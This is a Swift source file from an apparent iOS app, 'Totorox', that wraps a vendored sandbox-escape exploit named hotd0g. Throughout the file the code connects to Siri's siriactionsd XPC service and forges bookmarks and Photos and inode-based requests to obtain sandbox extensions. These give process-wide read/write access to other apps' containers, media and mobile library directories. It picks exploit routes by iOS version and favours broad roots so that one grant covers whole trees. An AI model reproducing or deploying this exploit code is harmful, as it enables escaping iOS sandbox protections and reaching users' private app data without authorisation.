import Foundation
import Darwin

/// Swift wrapper for the vendored `hotd0g` sandbox escape (GPL-3.0, see
/// `exploit/hotd0g/`, upstream https://github.com/lostfnm/hotd0g).
///
/// Totorox uses hotd0g as its primary sandbox-grant backend on iOS 15–18
/// (`majorVersion < 26`) and iOS 27.3 beta 2 – 27.3 RC (where Apple patched
/// `worse_query`), and as a silent fallback on iOS 26.0 – 27.3 beta 1 whenever
/// `worse_query` fails (`-6 WQ_ERR_NO_TOKEN`, missing App Group, etc.):
/// it resolves a forged bookmark through `siriactionsd`
/// (`com.apple.siri.VoiceShortcuts.xpc`) and consumes the returned sandbox
/// extension process-wide. That unlocks `/private/var/mobile/Containers`,
/// `/private/var/mobile/Media` and `/private/var/mobile/Library` read/write
/// without the kernel exploit.
enum Hotd0g {

    /// Upstream supports iOS 15.0 – 27.3 (RC).
    static let minimumMajorVersion = 15
    static let maximumMajorVersion = 27
    private static let connectRetryCooldown: TimeInterval = 60

    private static let queue = DispatchQueue(label: "com.vannhoc.totorox.hotd0g")
    private static let stateLock = NSLock()
    private static var configured = false
    private static var connectionOK = false
    private static var lastConnectFailureAt: Date?
    private static var grantedReadRoots: Set<String> = []
    private static var grantedWriteRoots: Set<String> = []
    /// Synthetic handle used for grants that consume the extension internally
    /// (`hd_photos_grant`, `hd_fid_grant`). hotd0g tokens are process-lifetime,
    /// so `SandboxGrantRouter.release` never releases them on iOS < 26.
    private static let syntheticHandle: Int64 = 1

    private static let mobileRoot = "/private/var/mobile"
    private static let mediaRoot = "/private/var/mobile/Media"
    private static let containersRoot = "/private/var/mobile/Containers"

    struct GrantResult {
        let granted: Bool
        let route: String
        let handle: Int64
        let detail: String
    }

    static var osMajorVersion: Int {
        ProcessInfo.processInfo.operatingSystemVersion.majorVersion
    }

    /// True on iOS 15–27 where upstream hotd0g is expected to work.
    static var isSupported: Bool {
        #if targetEnvironment(simulator)
        return false
        #else
        return osMajorVersion >= minimumMajorVersion && osMajorVersion <= maximumMajorVersion
        #endif
    }

    /// iOS 15–18 route used by `SandboxGrantRouter` (legacy range before iOS 26).
    static var isLegacyRouteSupported: Bool {
        #if targetEnvironment(simulator)
        return false
        #else
        return osMajorVersion >= minimumMajorVersion && osMajorVersion < 26
        #endif
    }

    /// True whenever `hotd0g` is the active sandbox-grant route on this device:
    /// iOS 15–18 (`majorVersion < 26`) or iOS 27.3 beta 2 – 27.3 RC (`24C` patched
    /// builds where `worse_query` no longer works). iOS 26.0 – 27.3 beta 1 keeps
    /// `worse_query` only.
    static var isActiveRoute: Bool {
        #if targetEnvironment(simulator)
        return false
        #else
        let v = ProcessInfo.processInfo.operatingSystemVersion
        return ExploitSupportPolicy.supportsHotd0g(
            major: v.majorVersion,
            minor: v.minorVersion,
            patch: v.patchVersion,
            build: AppInfo.osBuild
        )
        #endif
    }

    /// True whenever `hotd0g` is allowed as a fallback when `worse_query` fails
    /// (covers iOS 15.0–27.3 RC, excluding 27.3.1+ and 24D+).
    static var isFallbackSupported: Bool {
        #if targetEnvironment(simulator)
        return false
        #else
        let v = ProcessInfo.processInfo.operatingSystemVersion
        return ExploitSupportPolicy.supportsHotd0gFallback(
            major: v.majorVersion,
            minor: v.minorVersion,
            patch: v.patchVersion,
            build: AppInfo.osBuild
        )
        #endif
    }

    static func resetFallbackState() {
        stateLock.lock()
        lastConnectFailureAt = nil
        stateLock.unlock()
    }

    /// Connects to `com.apple.siri.VoiceShortcuts.xpc` (cached for the process).
    static func connect() -> Bool {
        #if targetEnvironment(simulator)
        return false
        #else
        return queue.sync { connectLocked(respectCooldown: false) }
        #endif
    }

    // MARK: - Grant

    /// Grants process-wide access to `path`. Returns `granted == true` only when
    /// `SandboxGrantRouter.verifyAccess` confirms real POSIX access afterwards.
    static func grant(path: String, requireWrite: Bool = false) -> GrantResult {
        #if targetEnvironment(simulator)
        return GrantResult(granted: false, route: "none", handle: -1, detail: "simulator")
        #else
        guard isSupported else {
            return GrantResult(granted: false, route: "none", handle: -1, detail: "unsupported iOS")
        }
        let canonical = canonicalPrivatePath(path)
        return queue.sync {
            grantLocked(canonical: canonical, requireWrite: requireWrite)
        }
        #endif
    }

    /// Maps `/var/...` to its real `/private/var/...` spelling (sandbox
    /// extensions are issued for the real path).
    static func canonicalPrivatePath(_ path: String) -> String {
        var p = path
        while p.count > 1 && p.hasSuffix("/") { p = String(p.dropLast()) }
        if p == "/var" { return "/private/var" }
        if p.hasPrefix("/var/") { return "/private" + p }
        return p
    }

    // MARK: - Internals

    private static func grantLocked(canonical: String, requireWrite: Bool) -> GrantResult {
        configureLocked()

        var st = stat()
        errno = 0
        let lstatOK = lstat(canonical, &st) == 0
        let lstatErrno = lstatOK ? 0 : errno
        let sandboxHidden = !lstatOK && (lstatErrno == EPERM || lstatErrno == EACCES)
        let target: String
        if lstatOK || sandboxHidden {
            target = canonical
        } else if requireWrite {
            // Writing a new file/folder: grant the nearest existing ancestor.
            let ancestor = SandboxGrantRouter.nearestExistingAncestor(of: canonical)
            guard ancestor.count > 1 else {
                return GrantResult(granted: false, route: "none", handle: -1,
                                   detail: "no grantable ancestor for \(canonical)")
            }
            target = canonicalPrivatePath(ancestor)
        } else {
            return GrantResult(granted: false, route: "none", handle: -1,
                               detail: "target missing: \(canonical) errno=\(lstatErrno)")
        }

        // Kernel exploit / MHA access already active: nothing to do.
        if SandboxGrantRouter.verifyAccess(path: target, requireWrite: requireWrite) == 0 {
            stateLock.lock()
            let covered = isCoveredLocked(target: target, requireWrite: requireWrite)
            stateLock.unlock()
            return GrantResult(granted: true,
                               route: covered ? "cached" : "existing",
                               handle: syntheticHandle,
                               detail: covered ? "covered by a previous hotd0g grant" : "already accessible")
        }

        if !connectionOK, !connectLocked(respectCooldown: true) {
            return GrantResult(granted: false, route: "none", handle: -1,
                               detail: "siriactionsd connect unavailable")
        }

        var details: [String] = []
        for candidate in candidateRoots(for: target) {
            let attempt = grantCandidate(candidate, target: target, requireWrite: requireWrite)
            if attempt.granted {
                stateLock.lock()
                grantedReadRoots.insert(target)
                grantedReadRoots.insert(candidate)
                if requireWrite {
                    grantedWriteRoots.insert(target)
                    if SandboxGrantRouter.verifyAccess(path: candidate, requireWrite: true) == 0 {
                        grantedWriteRoots.insert(candidate)
                    }
                }
                stateLock.unlock()
                log("hotd0g: granted path=\(target) via=\(candidate) route=\(attempt.route) \(attempt.detail)")
                return attempt
            }
            details.append("[\(candidate)] \(attempt.detail)")
        }
        return GrantResult(granted: false, route: "none", handle: -1,
                           detail: details.joined(separator: " | "))
    }

    private static func isCoveredLocked(target: String, requireWrite: Bool) -> Bool {
        let pool = requireWrite ? grantedWriteRoots : grantedReadRoots.union(grantedWriteRoots)
        return pool.contains { target == $0 || target.hasPrefix($0 + "/") }
    }

    /// Broad roots are tried first so one consumed extension covers a whole tree:
    /// Media, the app-data / app-group container classes, container root, then exact path.
    static func candidateRoots(for target: String) -> [String] {
        var roots: [String] = []
        if target == mediaRoot || target.hasPrefix(mediaRoot + "/") {
            roots.append(mediaRoot)
        } else if target.hasPrefix(containersRoot + "/") {
            let rest = target.dropFirst(containersRoot.count + 1)
            let parts = rest.split(separator: "/").map(String.init)
            if parts.count >= 2 {
                roots.append(containersRoot + "/" + parts[0] + "/" + parts[1])
            }
            if parts.count >= 3, parts[0] == "Data" || parts[0] == "Shared" {
                roots.append(containersRoot + "/" + parts[0] + "/" + parts[1] + "/" + parts[2])
            }
        }
        roots.append(target)
        var seen = Set<String>()
        return roots.filter { seen.insert($0).inserted }
    }

    private static func grantCandidate(_ candidate: String,
                                       target: String,
                                       requireWrite: Bool) -> GrantResult {
        var failures: [String] = []

        // PhotosFileProvider relative traversal: only Media and Containers.
        let photosEligible = candidate == mediaRoot
            || candidate.hasPrefix(mediaRoot + "/")
            || candidate.hasPrefix(containersRoot + "/")
        if photosEligible {
            let response = dict(hd_photos_grant(candidate))
            if flag(response, "ok"),
               SandboxGrantRouter.verifyAccess(path: target, requireWrite: requireWrite) == 0 {
                return GrantResult(granted: true, route: "photos", handle: syntheticHandle,
                                   detail: "token=\(text(response, "tokenClass"))")
            }
            failures.append("photos:\(failureText(response))")
        }

        // Direct bookmark resolve (the siriactionsd `resolveBookmarkData` bug).
        let bookmark = dict(hd_grant(candidate))
        if flag(bookmark, "ok"),
           SandboxGrantRouter.verifyAccess(path: target, requireWrite: requireWrite) == 0 {
            let rawHandle = (bookmark["handle"] as? NSNumber)?.int64Value ?? -1
            return GrantResult(granted: true, route: "bookmark",
                               handle: rawHandle > 0 ? rawHandle : syntheticHandle,
                               detail: "token=\(text(bookmark, "tokenClass"))")
        }
        failures.append("bookmark:\(failureText(bookmark))")

        // LocalStorage `fid=<inode>` namespace (covers /private/var/mobile/...).
        if candidate == mobileRoot || candidate.hasPrefix(mobileRoot + "/") {
            let fid = dict(hd_fid_grant(candidate))
            if flag(fid, "ok"),
               SandboxGrantRouter.verifyAccess(path: target, requireWrite: requireWrite) == 0 {
                return GrantResult(granted: true, route: "fid", handle: syntheticHandle,
                                   detail: "token=\(text(fid, "tokenClass")) ino=\(text(fid, "ino"))")
            }
            failures.append("fid:\(failureText(fid))")
        }

        return GrantResult(granted: false, route: "none", handle: -1,
                           detail: failures.joined(separator: "; "))
    }

    private static func connectLocked(respectCooldown: Bool) -> Bool {
        configureLocked()
        if respectCooldown {
            stateLock.lock()
            let inCooldown = lastConnectFailureAt.map { Date().timeIntervalSince($0) < connectRetryCooldown } ?? false
            stateLock.unlock()
            if inCooldown {
                return false
            }
        }
        let response = dict(hd_connect())
        connectionOK = flag(response, "ok")
        stateLock.lock()
        lastConnectFailureAt = connectionOK ? nil : Date()
        stateLock.unlock()
        let errText = text(response, "error")
        let errSuffix = errText.isEmpty ? "" : " err=\(errText)"
        log("hotd0g: connect ok=\(connectionOK) control=\(text(response, "control"))\(errSuffix)")
        return connectionOK
    }

    private static func configureLocked() {
        guard !configured else { return }
        configured = true
        hd_set_logger { line in
            log("hotd0g: \(line ?? "")")
        }
    }

    // MARK: - Dictionary helpers (shim returns untyped NSDictionary)

    private static func dict(_ value: Any?) -> [AnyHashable: Any] {
        value as? [AnyHashable: Any] ?? [:]
    }

    private static func flag(_ values: [AnyHashable: Any], _ key: String) -> Bool {
        if let b = values[key] as? Bool { return b }
        if let n = values[key] as? NSNumber { return n.boolValue }
        return false
    }

    private static func text(_ values: [AnyHashable: Any], _ key: String) -> String {
        if let s = values[key] as? String { return s }
        if let n = values[key] as? NSNumber { return n.stringValue }
        return ""
    }

    private static func failureText(_ values: [AnyHashable: Any]) -> String {
        for key in ["error", "detail", "stage"] {
            let value = text(values, key)
            if !value.isEmpty { return value }
        }
        return "failed"
    }
}
